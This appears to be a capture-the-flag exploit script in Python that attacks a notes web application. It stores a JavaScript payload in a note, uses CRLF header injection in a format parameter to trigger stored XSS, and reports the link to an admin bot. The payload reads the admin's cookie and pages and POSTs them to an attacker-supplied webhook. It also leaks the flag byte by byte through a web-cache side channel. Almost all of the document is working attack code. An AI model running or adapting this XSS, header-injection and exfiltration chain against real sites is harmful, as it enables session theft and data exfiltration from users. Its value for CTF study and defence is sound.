import re
import secrets
import sys
import time
from concurrent.futures import ThreadPoolExecutor
from urllib.parse import quote

import requests

URL = sys.argv[1] if len(sys.argv) > 1 else "https://idkthectf-annoying-notes.chals.io"
WEBHOOK = sys.argv[2] if len(sys.argv) > 2 else ""

PAYLOAD = """(async () => {
  const hit = k => fetch('http://127.0.0.1:5000/profile/TAG_' + k + '.js',
    {mode: 'no-cors', credentials: 'include'}).catch(() => 0);
  const read = u => fetch(u, {credentials: 'include', signal: AbortSignal.timeout(2500)})
    .then(r => r.text()).then(t => t.slice(0, 300)).catch(() => 'blocked');

  await hit('start');
  const pages = {};
  const paths = ['/', '/flag', '/raw/admin/0?fmt=txt', '/raw/admin/1?fmt=txt',
    'http://127.0.0.1:5000/notes', 'http://127.0.0.1:5000/profile'];
  await Promise.all(paths.map(async p => { pages[p] = await read(p); }));

  const dump = JSON.stringify({cookie: document.cookie, pages});
  if ('WEBHOOK') await fetch('WEBHOOK', {method: 'POST', mode: 'no-cors', body: dump}).catch(() => 0);

  const flag = (dump.match(/idk\\{[^}]+\\}/) || ['nothing found'])[0];
  const bytes = [...new TextEncoder().encode(flag)];
  await Promise.all([hit('len' + bytes.length), ...bytes.map((b, i) => hit(i + '_' + b))]);
  await hit('done');
})()"""

tag = secrets.token_hex(5)
alice = requests.Session()
alice.post(URL + "/login", data={"username": "alice", "password": "alice123"})


def cached(key):
    try:
        r = requests.get(f"{URL}/profile/{tag}_{key}.js", timeout=12, allow_redirects=False)
        return "Logged in as <b>admin" in r.text
    except requests.RequestException:
        return False


def save_note(content):
    page = alice.get(URL + "/notes").text
    csrf = re.search(r'name="csrf" value="([0-9a-f]+)"', page)[1]
    alice.post(URL + "/notes/save", data={"csrf": csrf, "content": content})
    page = alice.get(URL + "/notes").text
    return max(int(n) for n in re.findall(r"/raw/alice/(\d+)\?", page))


def wait_for(key, seconds):
    end = time.time() + seconds
    while time.time() < end:
        if cached(key):
            return True
        time.sleep(3)
    return False


note = save_note(PAYLOAD.replace("TAG", tag).replace("WEBHOOK", WEBHOOK))
xss = f"<h1><img src=x onerror=\"fetch('/raw/alice/{note}?fmt=txt').then(r=>r.text()).then(eval)\"></h1>"
fmt = "txt%0d%0aContent-Type:%20%0d%0aX-Content-Type-Options:test%0d%0a%0d%0a" + quote(xss, safe="")
alice.post(URL + "/report", data={"url": f"http://127.0.0.1:5001/raw/alice/{note}?fmt={fmt}"})
print("reported, waiting for the bot")

if not wait_for("start", 200):
    sys.exit("the bot never came")
print("bot is running the payload")
wait_for("done", 30)


def leak(i):
    for c in range(32, 127):
        if cached(f"{i}_{c}"):
            return chr(c)
    return "?"


with ThreadPoolExecutor(40) as pool:
    sizes = pool.map(lambda n: cached(f"len{n}"), range(1, 101))
    length = next((n for n, ok in enumerate(sizes, 1) if ok), 100)
    print("".join(pool.map(leak, range(length))))
